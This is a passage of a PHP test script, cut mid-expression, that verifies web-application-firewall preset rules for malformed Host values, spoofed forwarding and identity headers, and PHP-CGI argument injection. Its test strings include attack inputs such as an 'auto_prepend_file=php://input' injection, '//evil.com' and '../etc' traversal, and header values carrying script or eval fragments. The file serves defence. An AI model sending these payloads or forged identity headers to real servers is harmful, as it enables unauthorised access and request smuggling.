	$hostSyntax = isset($chains['secpreset_host_syntax_v1']) ? $chains['secpreset_host_syntax_v1'] : null;
	$hostSyntaxRe = is_array($hostSyntax) && isset($hostSyntax['models']['acl_header#allow']['val'])
		? '~' . $hostSyntax['models']['acl_header#allow']['val'] . '~' : '';
	preset_check('Host 语法兜底校验拒绝畸形主机/路径/分号污染（缺头放行）',
		is_array($hostSyntax) && $hostSyntax['table'] === '!sec_preset_deny'
		&& $hostSyntax['arr']['action'] === 'deny'
		&& isset($hostSyntax['models']['acl_header#present'], $hostSyntax['models']['acl_header#allow'])
		&& $hostSyntax['models']['acl_header#present']['header'] === 'Host'
		&& $hostSyntax['models']['acl_header#allow']['header'] === 'Host'
		&& intval($hostSyntax['models']['acl_header#allow']['revers']) === 1
		&& $hostSyntaxRe !== ''
		&& preg_match($hostSyntaxRe, 'example.com') === 1
		&& preg_match($hostSyntaxRe, 'example.com:8443') === 1
		&& preg_match($hostSyntaxRe, '[2001:db8::1]:443') === 1
		&& preg_match($hostSyntaxRe, 'example.com/path') === 0
		&& preg_match($hostSyntaxRe, 'example.com evil') === 0
		&& preg_match($hostSyntaxRe, 'example.com;x') === 0
		&& preg_match($hostSyntaxRe, 'example.com:99999') === 0
		&& preg_match($hostSyntaxRe, '//evil.com') === 0);
	preset_check('Host 语法兜底校验拒绝空标签/连字符边界/下划线并放行合法单标签与 punycode',
		$hostSyntaxRe !== ''
		&& preg_match($hostSyntaxRe, 'localhost') === 1
		&& preg_match($hostSyntaxRe, '127.0.0.1') === 1
		&& preg_match($hostSyntaxRe, 'xn--bcher-kva.example') === 1
		&& preg_match($hostSyntaxRe, 'evil..example.com') === 0
		&& preg_match($hostSyntaxRe, '-evil.example.com') === 0
		&& preg_match($hostSyntaxRe, 'evil-.example.com') === 0
		&& preg_match($hostSyntaxRe, 'evil_example.com') === 0);
	preset_check('污染型重写头 X-Original-URL / X-Rewrite-URL 被拒绝',
		isset($chains['secpreset_poison_xorig_v1'], $chains['secpreset_poison_xrewrite_v1'])
		&& $chains['secpreset_poison_xorig_v1']['arr']['action'] === 'deny'
		&& $chains['secpreset_poison_xorig_v1']['models']['acl_header']['header'] === 'X-Original-URL'
		&& $chains['secpreset_poison_xrewrite_v1']['models']['acl_header']['header'] === 'X-Rewrite-URL'
		&& $chains['secpreset_poison_xorig_v1']['models']['acl_header']['regex'] === 1);
	$poisonExtra = array(
		'secpreset_poison_xmethod_v1' => 'X-HTTP-Method-Override',
		'secpreset_poison_xmethod2_v1' => 'X-Method-Override',
		'secpreset_poison_xhttpmethod_v1' => 'X-HTTP-Method',
		'secpreset_poison_xorighost_v1' => 'X-Original-Host',
		'secpreset_poison_xoriguri_v1' => 'X-Original-URI',
		'secpreset_poison_xorigproto_v1' => 'X-Original-Proto',
		'secpreset_poison_xorigmethod_v1' => 'X-Original-Method',
		'secpreset_poison_xorigscheme_v1' => 'X-Original-Scheme',
		'secpreset_poison_xorigquery_v1' => 'X-Original-Query',
	);
	$poisonExtraOk = true;
	foreach ($poisonExtra as $chainName => $headerName) {
		if (!isset($chains[$chainName])
			|| $chains[$chainName]['table'] !== '!sec_preset_deny'
			|| $chains[$chainName]['arr']['action'] !== 'deny'
			|| !isset($chains[$chainName]['models']['acl_header'])
			|| $chains[$chainName]['models']['acl_header']['header'] !== $headerName
			|| intval($chains[$chainName]['models']['acl_header']['regex']) !== 1
			|| intval($chains[$chainName]['models']['acl_header']['nc']) !== 1
			|| $chains[$chainName]['models']['acl_header']['val'] !== '.*') {
			$poisonExtraOk = false;
		}
	}
	preset_check('方法覆盖头与 Host 覆盖头污染请求被拒绝', $poisonExtraOk);
	preset_check('X-Original-Path 路径覆盖污染头被拒绝',
		isset($chains['secpreset_poison_xorigpath_v1'])
		&& $chains['secpreset_poison_xorigpath_v1']['table'] === '!sec_preset_deny'
		&& $chains['secpreset_poison_xorigpath_v1']['arr']['action'] === 'deny'
		&& $chains['secpreset_poison_xorigpath_v1']['models']['acl_header']['header'] === 'X-Original-Path'
		&& intval($chains['secpreset_poison_xorigpath_v1']['models']['acl_header']['regex']) === 1
		&& intval($chains['secpreset_poison_xorigpath_v1']['models']['acl_header']['nc']) === 1
		&& $chains['secpreset_poison_xorigpath_v1']['models']['acl_header']['val'] === '.*');
	$round126Poison = array(
		'secpreset_poison_proxy_v1' => 'Proxy',
		'secpreset_poison_xhosthdr_v1' => 'X-Host',
		'secpreset_poison_xhttphostoverride_v1' => 'X-HTTP-Host-Override',
		'secpreset_poison_xorigcookie_v1' => 'X-Original-Cookie',
		'secpreset_poison_xfwdcookie_v1' => 'X-Forwarded-Cookie',
		'secpreset_poison_xurlscheme_v1' => 'X-Url-Scheme',
		'secpreset_poison_xauthreqemail_v1' => 'X-Auth-Request-Email',
		'secpreset_poison_xauthreqgroups_v1' => 'X-Auth-Request-Groups',
		'secpreset_poison_xfwdgroups_v1' => 'X-Forwarded-Groups',
		'secpreset_poison_xfwdroles_v1' => 'X-Forwarded-Roles',
		'secpreset_poison_xmsprincipal_v1' => 'X-MS-CLIENT-PRINCIPAL',
		'secpreset_poison_xmsprincipalid_v1' => 'X-MS-CLIENT-PRINCIPAL-ID',
		'secpreset_poison_xamznoidc_v1' => 'X-Amzn-Oidc-Data',
		'secpreset_poison_xamzntoken_v1' => 'X-Amzn-Oidc-Access-Token',
		'secpreset_poison_xgoogiap_v1' => 'X-Goog-IAP-JWT-Assertion',
		'secpreset_poison_xgoogauthuser_v1' => 'X-Goog-Authenticated-User-Email',
	);
	$round126Ok = true;
	foreach ($round126Poison as $chainName => $headerName) {
		if (!isset($chains[$chainName])
			|| $chains[$chainName]['table'] !== '!sec_preset_deny'
			|| $chains[$chainName]['arr']['action'] !== 'deny'
			|| !isset($chains[$chainName]['models']['acl_header'])
			|| $chains[$chainName]['models']['acl_header']['header'] !== $headerName
			|| intval($chains[$chainName]['models']['acl_header']['regex']) !== 1
			|| intval($chains[$chainName]['models']['acl_header']['nc']) !== 1
			|| $chains[$chainName]['models']['acl_header']['val'] !== '.*') {
			$round126Ok = false;
		}
	}
	preset_check('HTTPoxy Proxy 与主机/Cookie/云认证身份伪造头全部被拒绝', $round126Ok);
	$round128Poison = array(
		'secpreset_poison_proxyauth_v1' => 'Proxy-Authorization',
		'secpreset_poison_xsslclientcert_v1' => 'X-SSL-Client-Cert',
		'secpreset_poison_xsslclientverify_v1' => 'X-SSL-Client-Verify',
		'secpreset_poison_xsslclientdn_v1' => 'X-SSL-Client-DN',
		'secpreset_poison_xfwdtlsclientcert_v1' => 'X-Forwarded-Tls-Client-Cert',
		'secpreset_poison_xclientcerthdr_v1' => 'X-Client-Cert',
		'secpreset_poison_sslclientcert_v1' => 'SSL_CLIENT_CERT',
		'secpreset_poison_sslclientdn_v1' => 'SSL_CLIENT_S_DN',
		'secpreset_poison_xmsprincipalname_v1' => 'X-MS-CLIENT-PRINCIPAL-NAME',
		'secpreset_poison_xamznoidcidentity_v1' => 'X-Amzn-Oidc-Identity',
		'secpreset_poison_xgoogauthuserid_v1' => 'X-Goog-Authenticated-User-Id',
		'secpreset_poison_xauthreqpref_v1' => 'X-Auth-Request-Preferred-Username',
		'secpreset_poison_xremotegroups_v1' => 'X-Remote-Groups',
		'secpreset_poison_xauthreqroles_v1' => 'X-Auth-Request-Roles',
	);
	$round128Ok = true;
	foreach ($round128Poison as $chainName => $headerName) {
		if (!isset($chains[$chainName])
			|| $chains[$chainName]['table'] !== '!sec_preset_deny'
			|| $chains[$chainName]['arr']['action'] !== 'deny'
			|| !isset($chains[$chainName]['models']['acl_header'])
			|| $chains[$chainName]['models']['acl_header']['header'] !== $headerName
			|| intval($chains[$chainName]['models']['acl_header']['regex']) !== 1
			|| intval($chains[$chainName]['models']['acl_header']['nc']) !== 1
			|| $chains[$chainName]['models']['acl_header']['val'] !== '.*') {
			$round128Ok = false;
		}
	}
	preset_check('代理凭据头与 mTLS 客户端证书/云身份补充伪造头全部被拒绝', $round128Ok);
	$round129Poison = array(
		'secpreset_poison_xauthreqtoken_v1' => 'X-Auth-Request-Access-Token',
		'secpreset_poison_xauthreqidtoken_v1' => 'X-Auth-Request-Id-Token',
		'secpreset_poison_xfwdtoken_v1' => 'X-Forwarded-Access-Token',
		'secpreset_poison_xfwdidtoken_v1' => 'X-Forwarded-Id-Token',
		'secpreset_poison_xsslclientserial_v1' => 'X-SSL-Client-Serial',
		'secpreset_poison_xsslclientidn_v1' => 'X-SSL-Client-I-DN',
		'secpreset_poison_xfwdcertchain_v1' => 'X-Forwarded-Client-Cert-Chain',
		'secpreset_poison_xorigemail_v1' => 'X-Original-Email',
		'secpreset_poison_xremoteemail_v1' => 'X-Remote-Email',
	);
	$round129Ok = true;
	foreach ($round129Poison as $chainName => $headerName) {
		if (!isset($chains[$chainName])
			|| $chains[$chainName]['table'] !== '!sec_preset_deny'
			|| $chains[$chainName]['arr']['action'] !== 'deny'
			|| !isset($chains[$chainName]['models']['acl_header'])
			|| $chains[$chainName]['models']['acl_header']['header'] !== $headerName
			|| intval($chains[$chainName]['models']['acl_header']['regex']) !== 1
			|| intval($chains[$chainName]['models']['acl_header']['nc']) !== 1
			|| $chains[$chainName]['models']['acl_header']['val'] !== '.*') {
			$round129Ok = false;
		}
	}
	preset_check('访问令牌与 mTLS 补充/邮箱身份伪造头全部被拒绝', $round129Ok);
	$round133Poison = array(
		'secpreset_poison_xsslclientfpr_v1' => 'X-SSL-Client-Fingerprint',
		'secpreset_poison_xsslclientcertfpr_v1' => 'X-SSL-Client-Cert-Fingerprint',
		'secpreset_poison_xclientcertfpr_v1' => 'X-Client-Cert-Fingerprint',
		'secpreset_poison_xfwdcertfpr_v1' => 'X-Forwarded-Client-Cert-Fingerprint',
		'secpreset_poison_xsslclientsan_v1' => 'X-SSL-Client-San',
		'secpreset_poison_xclientcertdn_v1' => 'X-Client-Cert-DN',
	);
	$round133Ok = true;
	foreach ($round133Poison as $chainName => $headerName) {
		if (!isset($chains[$chainName])
			|| $chains[$chainName]['table'] !== '!sec_preset_deny'
			|| $chains[$chainName]['arr']['action'] !== 'deny'
			|| !isset($chains[$chainName]['models']['acl_header'])
			|| $chains[$chainName]['models']['acl_header']['header'] !== $headerName
			|| intval($chains[$chainName]['models']['acl_header']['regex']) !== 1
			|| intval($chains[$chainName]['models']['acl_header']['nc']) !== 1
			|| $chains[$chainName]['models']['acl_header']['val'] !== '.*') {
			$round133Ok = false;
		}
	}
	preset_check('mTLS 证书指纹/SAN/DN 伪造头全部被拒绝', $round133Ok);

	preset_check('漏洞利用规则拦截 PHP-CGI 查询串参数注入且不误伤普通参数',
		$exploitRe !== ''
		&& preg_match($exploitRe, '?-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input') === 1
		&& preg_match($exploitRe, '%ADd+auto_prepend_file=php://input') === 1
		&& preg_match($exploitRe, '%2Dd+auto_prepend_file%3Dphp://input') === 1
		&& preg_match($exploitRe, 'allow_url_include=1') === 1
		&& preg_match($exploitRe, 'auto_append_file=php://input') === 1
		&& preg_match($exploitRe, 'auto_prepend_file') === 0
		&& preg_match($exploitRe, '?d=1&allow=on') === 0
		&& preg_match($exploitRe, 'hello world') === 0);
	$xfwdHost = isset($chains['secpreset_poison_xfwdhost_v1']) ? $chains['secpreset_poison_xfwdhost_v1'] : null;
	preset_check('X-Forwarded-Host 伪造污染按绑定域名白名单拒绝（缺头放行）',
		is_array($xfwdHost) && $xfwdHost['table'] === '!sec_preset_deny'
		&& $xfwdHost['arr']['action'] === 'deny'
		&& isset($xfwdHost['models']['acl_header#present'], $xfwdHost['models']['acl_header#allow'])
		&& $xfwdHost['models']['acl_header#present']['header'] === 'X-Forwarded-Host'
		&& intval($xfwdHost['models']['acl_header#present']['regex']) === 1
		&& $xfwdHost['models']['acl_header#present']['val'] === '.*'
		&& $xfwdHost['models']['acl_header#allow']['header'] === 'X-Forwarded-Host'
		&& intval($xfwdHost['models']['acl_header#allow']['revers']) === 1
		&& intval($xfwdHost['models']['acl_header#allow']['regex']) === 1
		&& intval($xfwdHost['models']['acl_header#allow']['nc']) === 1
		&& strpos($xfwdHost['models']['acl_header#allow']['val'], 'example\.com') !== false
		&& $xfwdHost['models']['acl_header#allow']['val'] === $hostGuard['models']['acl_header']['val']);
	$xfwdProto = isset($chains['secpreset_poison_xfwdproto_v1']) ? $chains['secpreset_poison_xfwdproto_v1'] : null;
	$protoRe = is_array($xfwdProto) && isset($xfwdProto['models']['acl_header#allow']['val'])
		? '~' . $xfwdProto['models']['acl_header#allow']['val'] . '~i' : '';
	preset_check('X-Forwarded-Proto 非法协议值污染请求被拒绝（缺头放行）',
		is_array($xfwdProto) && $xfwdProto['table'] === '!sec_preset_deny'
		&& $xfwdProto['arr']['action'] === 'deny'
		&& isset($xfwdProto['models']['acl_header#present'], $xfwdProto['models']['acl_header#allow'])
		&& $xfwdProto['models']['acl_header#present']['header'] === 'X-Forwarded-Proto'
		&& intval($xfwdProto['models']['acl_header#present']['regex']) === 1
		&& $xfwdProto['models']['acl_header#present']['val'] === '.*'
		&& $xfwdProto['models']['acl_header#allow']['header'] === 'X-Forwarded-Proto'
		&& intval($xfwdProto['models']['acl_header#allow']['revers']) === 1
		&& intval($xfwdProto['models']['acl_header#allow']['regex']) === 1
		&& $protoRe !== ''
		&& preg_match($protoRe, 'https') === 1
		&& preg_match($protoRe, 'https,http') === 1
		&& preg_match($protoRe, 'wss') === 1
		&& preg_match($protoRe, 'javascript') === 0
		&& preg_match($protoRe, 'http://evil') === 0);
	$xfwdPort = isset($chains['secpreset_poison_xfwdport_v1']) ? $chains['secpreset_poison_xfwdport_v1'] : null;
	$portRe = is_array($xfwdPort) && isset($xfwdPort['models']['acl_header#allow']['val'])
		? '~' . $xfwdPort['models']['acl_header#allow']['val'] . '~i' : '';
	preset_check('X-Forwarded-Port 非数字/越界端口污染请求被拒绝（缺头放行）',
		is_array($xfwdPort) && $xfwdPort['table'] === '!sec_preset_deny'
		&& $xfwdPort['arr']['action'] === 'deny'
		&& isset($xfwdPort['models']['acl_header#present'], $xfwdPort['models']['acl_header#allow'])
		&& $xfwdPort['models']['acl_header#present']['header'] === 'X-Forwarded-Port'
		&& intval($xfwdPort['models']['acl_header#present']['regex']) === 1
		&& $xfwdPort['models']['acl_header#present']['val'] === '.*'
		&& $xfwdPort['models']['acl_header#allow']['header'] === 'X-Forwarded-Port'
		&& intval($xfwdPort['models']['acl_header#allow']['revers']) === 1
		&& intval($xfwdPort['models']['acl_header#allow']['regex']) === 1
		&& $portRe !== ''
		&& preg_match($portRe, '443') === 1
		&& preg_match($portRe, '443,8443') === 1
		&& preg_match($portRe, '65535') === 1
		&& preg_match($portRe, '0') === 0
		&& preg_match($portRe, '65536') === 0
		&& preg_match($portRe, '70000') === 0
		&& preg_match($portRe, 'abc') === 0
		&& preg_match($portRe, '443,evil') === 0);
	$xfwdScheme = isset($chains['secpreset_poison_xfwdscheme_v1']) ? $chains['secpreset_poison_xfwdscheme_v1'] : null;
	$schemeRe = is_array($xfwdScheme) && isset($xfwdScheme['models']['acl_header#allow']['val'])
		? '~' . $xfwdScheme['models']['acl_header#allow']['val'] . '~i' : '';
	preset_check('X-Forwarded-Scheme 非法协议值污染请求被拒绝（缺头放行）',
		is_array($xfwdScheme) && $xfwdScheme['table'] === '!sec_preset_deny'
		&& $xfwdScheme['arr']['action'] === 'deny'
		&& isset($xfwdScheme['models']['acl_header#present'], $xfwdScheme['models']['acl_header#allow'])
		&& $xfwdScheme['models']['acl_header#present']['header'] === 'X-Forwarded-Scheme'
		&& $xfwdScheme['models']['acl_header#allow']['header'] === 'X-Forwarded-Scheme'
		&& intval($xfwdScheme['models']['acl_header#allow']['revers']) === 1
		&& $schemeRe !== ''
		&& preg_match($schemeRe, 'https') === 1
		&& preg_match($schemeRe, 'https,http') === 1
		&& preg_match($schemeRe, 'wss') === 1
		&& preg_match($schemeRe, 'javascript') === 0
		&& preg_match($schemeRe, 'http://evil') === 0);
	$xfwdSsl = isset($chains['secpreset_poison_xfwdssl_v1']) ? $chains['secpreset_poison_xfwdssl_v1'] : null;
	$sslRe = is_array($xfwdSsl) && isset($xfwdSsl['models']['acl_header#allow']['val'])
		? '~' . $xfwdSsl['models']['acl_header#allow']['val'] . '~i' : '';
	preset_check('X-Forwarded-Ssl 非法布尔值污染请求被拒绝（缺头放行）',
		is_array($xfwdSsl) && $xfwdSsl['table'] === '!sec_preset_deny'
		&& $xfwdSsl['arr']['action'] === 'deny'
		&& isset($xfwdSsl['models']['acl_header#present'], $xfwdSsl['models']['acl_header#allow'])
		&& $xfwdSsl['models']['acl_header#present']['header'] === 'X-Forwarded-Ssl'
		&& $xfwdSsl['models']['acl_header#allow']['header'] === 'X-Forwarded-Ssl'
		&& intval($xfwdSsl['models']['acl_header#allow']['revers']) === 1
		&& $sslRe !== ''
		&& preg_match($sslRe, 'on') === 1
		&& preg_match($sslRe, 'off') === 1
		&& preg_match($sslRe, 'true') === 1
		&& preg_match($sslRe, '0') === 1
		&& preg_match($sslRe, 'on;evil') === 0
		&& preg_match($sslRe, 'javascript') === 0);
	$xfwdPrefix = isset($chains['secpreset_poison_xfwdprefix_v1']) ? $chains['secpreset_poison_xfwdprefix_v1'] : null;
	$prefixRe = is_array($xfwdPrefix) && isset($xfwdPrefix['models']['acl_header#allow']['val'])
		? '~' . $xfwdPrefix['models']['acl_header#allow']['val'] . '~i' : '';
	preset_check('X-Forwarded-Prefix 路径前缀污染请求被拒绝（缺头放行）',
		is_array($xfwdPrefix) && $xfwdPrefix['table'] === '!sec_preset_deny'
		&& $xfwdPrefix['arr']['action'] === 'deny'
		&& isset($xfwdPrefix['models']['acl_header#present'], $xfwdPrefix['models']['acl_header#allow'])
		&& $xfwdPrefix['models']['acl_header#present']['header'] === 'X-Forwarded-Prefix'
		&& $xfwdPrefix['models']['acl_header#allow']['header'] === 'X-Forwarded-Prefix'
		&& intval($xfwdPrefix['models']['acl_header#allow']['revers']) === 1
		&& $prefixRe !== ''
		&& preg_match($prefixRe, '/') === 1
		&& preg_match($prefixRe, '/app') === 1
		&& preg_match($prefixRe, '/app/v1/') === 1
		&& preg_match($prefixRe, '/.well-known') === 1
		&& preg_match($prefixRe, '//evil.com') === 0
		&& preg_match($prefixRe, '/../etc') === 0
		&& preg_match($prefixRe, '/a%2e%2e/b') === 0
		&& preg_match($prefixRe, '/app?x=1') === 0
		&& preg_match($prefixRe, 'http://evil') === 0
		&& preg_match($prefixRe, '/app\\evil') === 0);
	$xfwdProtocol = isset($chains['secpreset_poison_xfwdprotocol_v1']) ? $chains['secpreset_poison_xfwdprotocol_v1'] : null;
	$protocolRe = is_array($xfwdProtocol) && isset($xfwdProtocol['models']['acl_header#allow']['val'])
		? '~' . $xfwdProtocol['models']['acl_header#allow']['val'] . '~i' : '';
	preset_check('X-Forwarded-Protocol 非法协议值污染请求被拒绝（缺头放行）',
		is_array($xfwdProtocol) && $xfwdProtocol['table'] === '!sec_preset_deny'
		&& $xfwdProtocol['arr']['action'] === 'deny'
		&& isset($xfwdProtocol['models']['acl_header#present'], $xfwdProtocol['models']['acl_header#allow'])
		&& $xfwdProtocol['models']['acl_header#present']['header'] === 'X-Forwarded-Protocol'
		&& $xfwdProtocol['models']['acl_header#allow']['header'] === 'X-Forwarded-Protocol'
		&& intval($xfwdProtocol['models']['acl_header#allow']['revers']) === 1
		&& $protocolRe !== ''
		&& preg_match($protocolRe, 'https') === 1
		&& preg_match($protocolRe, 'https,http') === 1
		&& preg_match($protocolRe, 'wss') === 1
		&& preg_match($protocolRe, 'javascript') === 0
		&& preg_match($protocolRe, 'http://evil') === 0);
	$frontHttps = isset($chains['secpreset_poison_frontendhttps_v1']) ? $chains['secpreset_poison_frontendhttps_v1'] : null;
	$fehRe = is_array($frontHttps) && isset($frontHttps['models']['acl_header#allow']['val'])
		? '~' . $frontHttps['models']['acl_header#allow']['val'] . '~i' : '';
	preset_check('Front-End-Https 非法布尔值污染请求被拒绝（缺头放行）',
		is_array($frontHttps) && $frontHttps['table'] === '!sec_preset_deny'
		&& $frontHttps['arr']['action'] === 'deny'
		&& isset($frontHttps['models']['acl_header#present'], $frontHttps['models']['acl_header#allow'])
		&& $frontHttps['models']['acl_header#present']['header'] === 'Front-End-Https'
		&& $frontHttps['models']['acl_header#allow']['header'] === 'Front-End-Https'
		&& intval($frontHttps['models']['acl_header#allow']['revers']) === 1
		&& $fehRe !== ''
		&& preg_match($fehRe, 'on') === 1
		&& preg_match($fehRe, 'off') === 1
		&& preg_match($fehRe, 'true') === 1
		&& preg_match($fehRe, 'on;evil') === 0
		&& preg_match($fehRe, 'javascript') === 0);
	$xfwdPath = isset($chains['secpreset_poison_xfwdpath_v1']) ? $chains['secpreset_poison_xfwdpath_v1'] : null;
	$xfwdPathRe = is_array($xfwdPath) && isset($xfwdPath['models']['acl_header#allow']['val'])
		? '~' . $xfwdPath['models']['acl_header#allow']['val'] . '~i' : '';
	preset_check('X-Forwarded-Path 路径前缀污染请求被拒绝（缺头放行）',
		is_array($xfwdPath) && $xfwdPath['table'] === '!sec_preset_deny'
		&& $xfwdPath['arr']['action'] === 'deny'
		&& isset($xfwdPath['models']['acl_header#present'], $xfwdPath['models']['acl_header#allow'])
		&& $xfwdPath['models']['acl_header#present']['header'] === 'X-Forwarded-Path'
		&& intval($xfwdPath['models']['acl_header#present']['regex']) === 1
		&& $xfwdPath['models']['acl_header#present']['val'] === '.*'
		&& $xfwdPath['models']['acl_header#allow']['header'] === 'X-Forwarded-Path'
		&& intval($xfwdPath['models']['acl_header#allow']['revers']) === 1
		&& $xfwdPathRe !== ''
		&& preg_match($xfwdPathRe, '/') === 1
		&& preg_match($xfwdPathRe, '/app/v1') === 1
		&& preg_match($xfwdPathRe, '//evil.com') === 0
		&& preg_match($xfwdPathRe, '/../etc') === 0
		&& preg_match($xfwdPathRe, '/a%2e%2e/b') === 0
		&& preg_match($xfwdPathRe, '/app?x=1') === 0
		&& preg_match($xfwdPathRe, 'http://evil') === 0);
	$realIp = isset($chains['secpreset_poison_xrealip_v1']) ? $chains['secpreset_poison_xrealip_v1'] : null;
	$realIpRe = is_array($realIp) && isset($realIp['models']['acl_header#allow']['val'])
		? '~' . $realIp['models']['acl_header#allow']['val'] . '~i' : '';
	preset_check('X-Real-IP 非法地址污染请求被拒绝（缺头放行）',
		is_array($realIp) && $realIp['table'] === '!sec_preset_deny'
		&& $realIp['arr']['action'] === 'deny'
		&& isset($realIp['models']['acl_header#present'], $realIp['models']['acl_header#allow'])
		&& $realIp['models']['acl_header#present']['header'] === 'X-Real-IP'
		&& intval($realIp['models']['acl_header#present']['regex']) === 1
		&& $realIp['models']['acl_header#present']['val'] === '.*'
		&& $realIp['models']['acl_header#allow']['header'] === 'X-Real-IP'
		&& intval($realIp['models']['acl_header#allow']['revers']) === 1
		&& $realIpRe !== ''
		&& preg_match($realIpRe, '203.0.113.10') === 1
		&& preg_match($realIpRe, '2001:db8::1') === 1
		&& preg_match($realIpRe, '[2001:db8::1]') === 1
		&& preg_match($realIpRe, '203.0.113.10, 198.51.100.7') === 1
		&& preg_match($realIpRe, 'evil') === 0
		&& preg_match($realIpRe, '999.999.999.999') === 0
		&& preg_match($realIpRe, '203.0.113.10;x') === 0
		&& preg_match($realIpRe, '203.0.113.10/path') === 0);
	$xfwdServer = isset($chains['secpreset_poison_xfwdsrv_v1']) ? $chains['secpreset_poison_xfwdsrv_v1'] : null;
	$xfwdServerRe = is_array($xfwdServer) && isset($xfwdServer['models']['acl_header#allow']['val'])
		? '~' . $xfwdServer['models']['acl_header#allow']['val'] . '~i' : '';
	preset_check('X-Forwarded-Server 非法主机语法污染请求被拒绝（缺头放行）',
		is_array($xfwdServer) && $xfwdServer['table'] === '!sec_preset_deny'
		&& $xfwdServer['arr']['action'] === 'deny'
		&& isset($xfwdServer['models']['acl_header#present'], $xfwdServer['models']['acl_header#allow'])
		&& $xfwdServer['models']['acl_header#present']['header'] === 'X-Forwarded-Server'
		&& intval($xfwdServer['models']['acl_header#present']['regex']) === 1
		&& $xfwdServer['models']['acl_header#present']['val'] === '.*'
		&& $xfwdServer['models']['acl_header#allow']['header'] === 'X-Forwarded-Server'
		&& intval($xfwdServer['models']['acl_header#allow']['revers']) === 1
		&& $xfwdServerRe !== ''
		&& preg_match($xfwdServerRe, 'proxy.internal') === 1
		&& preg_match($xfwdServerRe, 'cdn.example.com:8443') === 1
		&& preg_match($xfwdServerRe, '10.0.0.1') === 1
		&& preg_match($xfwdServerRe, 'proxy.internal, cdn.example.com') === 1
		&& preg_match($xfwdServerRe, 'proxy evil') === 0
		&& preg_match($xfwdServerRe, 'proxy/path') === 0
		&& preg_match($xfwdServerRe, 'proxy;evil') === 0
		&& preg_match($xfwdServerRe, '//evil.com') === 0);
	$xfwdFor = isset($chains['secpreset_poison_xff_v1']) ? $chains['secpreset_poison_xff_v1'] : null;
	$xffRe = is_array($xfwdFor) && isset($xfwdFor['models']['acl_header#allow']['val'])
		? '~' . $xfwdFor['models']['acl_header#allow']['val'] . '~i' : '';
	preset_check('X-Forwarded-For 非法地址列表污染请求被拒绝（缺头放行）',
		is_array($xfwdFor) && $xfwdFor['table'] === '!sec_preset_deny'
		&& $xfwdFor['arr']['action'] === 'deny'
		&& isset($xfwdFor['models']['acl_header#present'], $xfwdFor['models']['acl_header#allow'])
		&& $xfwdFor['models']['acl_header#present']['header'] === 'X-Forwarded-For'
		&& intval($xfwdFor['models']['acl_header#present']['regex']) === 1
		&& $xfwdFor['models']['acl_header#present']['val'] === '.*'
		&& $xfwdFor['models']['acl_header#allow']['header'] === 'X-Forwarded-For'
		&& intval($xfwdFor['models']['acl_header#allow']['revers']) === 1
		&& $xffRe !== ''
		&& preg_match($xffRe, '203.0.113.10') === 1
		&& preg_match($xffRe, '203.0.113.10, 198.51.100.7') === 1
		&& preg_match($xffRe, '2001:db8::1') === 1
		&& preg_match($xffRe, '[2001:db8::1]:4711') === 1
		&& preg_match($xffRe, '203.0.113.10:8080') === 1
		&& preg_match($xffRe, 'unknown') === 1
		&& preg_match($xffRe, 'evil') === 0
		&& preg_match($xffRe, '999.999.999.999') === 0
		&& preg_match($xffRe, '203.0.113.10;x') === 0
		&& preg_match($xffRe, '203.0.113.10/path') === 0);
	$fwdHdr = isset($chains['secpreset_poison_forwarded_v1']) ? $chains['secpreset_poison_forwarded_v1'] : null;
	$fwdRe = is_array($fwdHdr) && isset($fwdHdr['models']['acl_header#allow']['val'])
		? '~' . $fwdHdr['models']['acl_header#allow']['val'] . '~i' : '';
	preset_check('Forwarded 非法转发头污染请求被拒绝（缺头放行）',
		is_array($fwdHdr) && $fwdHdr['table'] === '!sec_preset_deny'
		&& $fwdHdr['arr']['action'] === 'deny'
		&& isset($fwdHdr['models']['acl_header#present'], $fwdHdr['models']['acl_header#allow'])
		&& $fwdHdr['models']['acl_header#present']['header'] === 'Forwarded'
		&& intval($fwdHdr['models']['acl_header#present']['regex']) === 1
		&& $fwdHdr['models']['acl_header#present']['val'] === '.*'
		&& $fwdHdr['models']['acl_header#allow']['header'] === 'Forwarded'
		&& intval($fwdHdr['models']['acl_header#allow']['revers']) === 1
		&& $fwdRe !== ''
		&& preg_match($fwdRe, 'for=192.0.2.43') === 1
		&& preg_match($fwdRe, 'for=192.0.2.60;proto=http;by=203.0.113.43') === 1
		&& preg_match($fwdRe, 'for="[2001:db8:cafe::17]:4711"') === 1
		&& preg_match($fwdRe, 'for=192.0.2.43, for=198.51.100.17') === 1
		&& preg_match($fwdRe, 'proto=https;host=example.com') === 1
		&& preg_match($fwdRe, 'for=192.0.2.43 <script>') === 0
		&& preg_match($fwdRe, 'for=1.2.3.4/path') === 0
		&& preg_match($fwdRe, 'for=1.2.3.4;eval{') === 0
		&& preg_match($fwdRe, 'for=1.2.3.4%0d') === 0);
	$clientIpRules = array(
		'secpreset_poison_xclientip_v1' => 'X-Client-IP',
		'secpreset_poison_clientip_v1' => 'Client-IP',
	);
	$clientIpOk = true;
	foreach ($clientIpRules as $chainName => $headerName) {
		$chain = isset($chains[$chainName]) ? $chains[$chainName] : null;
		$re = is_array($chain) && isset($chain['models']['acl_header#allow']['val'])
			? '~' . $chain['models']['acl_header#allow']['val'] . '~i' : '';
		if (!is_array($chain) || $chain['table'] !== '!sec_preset_deny'
			|| $chain['arr']['action'] !== 'deny'
			|| !isset($chain['models']['acl_header#present'], $chain['models']['acl_header#allow'])
			|| $chain['models']['acl_header#present']['header'] !== $headerName
			|| intval($chain['models']['acl_header#present']['regex']) !== 1
			|| $chain['models']['acl_header#present']['val'] !== '.*'
			|| $chain['models']['acl_header#allow']['header'] !== $headerName
			|| intval($chain['models']['acl_header#allow']['revers']) !== 1
			|| $re === ''
			|| preg_match($re, '203.0.113.10') !== 1
			|| preg_match($re, '2001:db8::1') !== 1
			|| preg_match($re, '203.0.113.10, 198.51.100.7') !== 1
			|| preg_match($re, 'evil') !== 0
			|| preg_match($re, '203.0.113.10;x') !== 0
			|| preg_match($re, '203.0.113.10/path') !== 0) {
			$clientIpOk = false;
		}
	}
	preset_check('X-Client-IP 与 Client-IP 非法地址列表污染请求被拒绝（缺头放行）', $clientIpOk);
	preset_check('X-Forwarded-Uri 路径覆盖污染头被拒绝',
		isset($chains['secpreset_poison_xfwdui_v1'])
		&& $chains['secpreset_poison_xfwdui_v1']['table'] === '!sec_preset_deny'
		&& $chains['secpreset_poison_xfwdui_v1']['arr']['action'] === 'deny'
		&& $chains['secpreset_poison_xfwdui_v1']['models']['acl_header']['header'] === 'X-Forwarded-Uri'
		&& intval($chains['secpreset_poison_xfwdui_v1']['models']['acl_header']['regex']) === 1
		&& intval($chains['secpreset_poison_xfwdui_v1']['models']['acl_header']['nc']) === 1
